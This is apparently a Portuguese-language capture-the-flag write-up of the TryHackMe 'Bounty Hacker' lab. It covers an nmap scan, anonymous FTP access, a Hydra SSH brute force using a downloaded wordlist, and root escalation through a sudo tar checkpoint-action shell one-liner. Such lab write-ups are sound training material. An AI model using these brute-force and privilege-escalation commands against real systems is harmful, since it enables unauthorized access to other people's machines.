# Room: [Bounty Hacker](https://tryhackme.com/room/cowboyhacker) — TryHackMe

**Dificuldade:** Easy  
**Categoria:** Web  
**Data:** Março/2026

---

## Sumário
- [Preparação](#preparação)
- [Reconhecimento](#reconhecimento)
- [Enumeração](#enumeração)
- [Exploração](#exploração)
- [Escalada de Privilégio](#escalada)
- [Conclusão](#conclusão)

---

---

## Preparação

Sem perder tempo, já marco a primeira flag apenas por iniciar a máquina.

Antes de tudo crio uma variável de ambiente chamada IP com o ip da máquina. Gosto de fazer isso para ficar mais fácil quando for utilizar o endereço no terminal.

```bash
export IP=10.65.141.201 
```
---

## Reconhecimento

Antes de tudo, coloquei o IP no browser para verificar se havia algum site funcionando. Ao fazer isso vemos a seguinte página:

![Site](assets/site.png)

Nada demais.

Tento procurar algo no código fonte da página:

![Código-Fonte](assets/codigopage.png)

Nada demais também.

Como última tentativa de achar algo na superfície do site, tento acessar o documento robots.txt da página:

![robots.txt do site](assets/robotssite.png)

Ainda nada, pelo menos agora sabemos que o site está rodando num Apache 2.4.41 em um host Ubuntu.

Daqui parti para o escaneamento do host através do [nmap](https://nmap.org/download) com o seguinte comando:

```bash
nmap -v -A -T4 -sC -sV -p- -oN thm/bounty_hacker/initial_enum.txt $IP
```

comando    |funcionalidade
-----------|----------
v          |scan verboso
A          |modo agressivo
T4         |escaneia mais rapidamente
sC         |roda com scripts padrões
sV         |enumera versões
p-         |escaneia todas as portas
oN         |redireciona a saida para um arquivo formatado
thm/bounty_hacker/*    |caminho do arquivo para onde a saída será redirecionada

---

## Enumeração

Analisando o [arquivo de saída](assets/initial_enum.txt) do nmap vemos três portas abertas:

porta | serviço
------|--------
21    |FTP
22    |SSH
80    |Servidor Web

Após a descoberta das portas, concluo a segunda questão.

Ao analisar a saída da porta 21, vejo que o acesso ao serviço do FTP é permitido através da credencial `anonymous`. Ou seja, através desse usuário e sem senha ou outro mecanismo de segurança, consigo operar no servidor FTP.

Uso o seguinte comando para acessá-lo:

```bash
ftp anonymous@$IP
```
![Listagem FTP](assets/listagemftp.png)

Ao garantir o acesso, faço a listagem dos arquivos no servidor e percebo dois arquivos: `locks.txt` e `task.txt`. Puxo os dois arquivos para minha máquina através do comando `get` e na minha máquina acesso o conteúdo deles.

O `task.txt` contém uma lista de tarefas escritas por `lin`, o que já conclui a terceira questão sobre a autoria da lista de tarefas. E o `locks.txt` contém uma wordlist de senhas.

---

## Exploração

Ao obter os arquivos através do serviço FTP inseguro, podemos presumir que um usuário `lin` existe no sistema. Com isso e com a wordlist que pegamos do mesmo servidor, tento um brute force no serviço SSH da máquina com a ferramenta [Hydra](https://github.com/vanhauser-thc/thc-hydra). Uso o seguinte comando:

```bash
hydra -l lin -P locks.txt -o ./hydraresult.txt ssh://$IP
```

comando    |resultado
-----------|--------
-l         |usa o usuário especificado
-P         |usa a wordlist de senha especificada
ssh://     |utiliza o serviço ssh na porta 22

Alguns segundos depois, vem o resultado da ferramenta:

```bash
# Hydra v9.6 run at 2026-03-13 18:45:41 on 10.65.141.201 ssh (hydra -l lin -P locks.txt -o ./hydraresult.txt ssh://10.65.141.201)
[22][ssh] host: 10.65.141.201   login: lin   password: Red*...*
```

Com o brute force bem-sucedido, conseguimos a resposta para a quarta e quinta questão.

Fazemos a conexão no serviço SSH com as credenciais obtidas:

```bash
ssh lin@$IP
```

Coloco a senha e garanto o acesso ssh na máquina:

![SSH Success](assets/sshsuccess.png)

Ao entrar, listo o diretório atual para ver se já encontro a primeira flag que está contida em um arquivo de nome `user.txt`, conforme indicado na sexta questão.

![User.txt](assets/usertxt.png)

Uso o comando `cat` + nome do arquivo para visualizar seu conteúdo e obtenho a primeira flag:

`THM{CR1...`

Ao obter a primeira flag, respondo a sexta questão.

---

## Escalada de Privilégio

Dentro do usuário `lin`, antes de tudo rodo o seguinte comando:

```bash
sudo -l
```

Dessa forma consigo ver os binários em que o usuário tem acesso com sudo, percebo que o usuário tem acesso ao sudo com o binário `tar`.

Acessando o [GTFObins](https://gtfobins.org/gtfobins/tar/), vejo que é possível abrir uma shell através do `tar` com o sudo. Então rodo o seguinte comando:

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```
Abro a shell e ao digitar o comando `id`, vejo que estou logado como root com sucesso.

![Escalando para root](assets/escalandopraroot.png)

Agora, para a última questão, preciso encontrar o arquivo `root.txt` que contém a segunda flag. Então utilizo o seguinte comando:

```bash
find / -name "root.txt" 2>/dev/null
```
comando    |resultado
-----------|--------
find       |procura por arquivos
/          |procura desde o diretório raiz
name       |procura por um nome específico
2>/dev/null|operador especial que redireciona erros para o "lixo"

Após alguns segundos, obtenho a saída do comando e vejo que o arquivo estava no diretório home do root mesmo.

![Local arquivo root](assets/localarqroot.png)

Assim, uso cat no arquivo e obtenho a segunda flag:

THM{B0U...

Respondo a sétima e última pergunta e assim, concluo a máquina.

---

## Conclusão

Nesse room percebe-se o quão importante é a boa configuração de servidores FTP, sem a opção de login anônimo ativada, não conseguiríamos o acesso e eventualmente exfiltrar dados sensíveis dentro da infraestrutura do website.

Além de designar somente a permissão de super-usuário realmente necessária a usuários comuns. Sem a permissão de execução do binário com sudo, talvez não conseguiríamos a escalada de privilégios.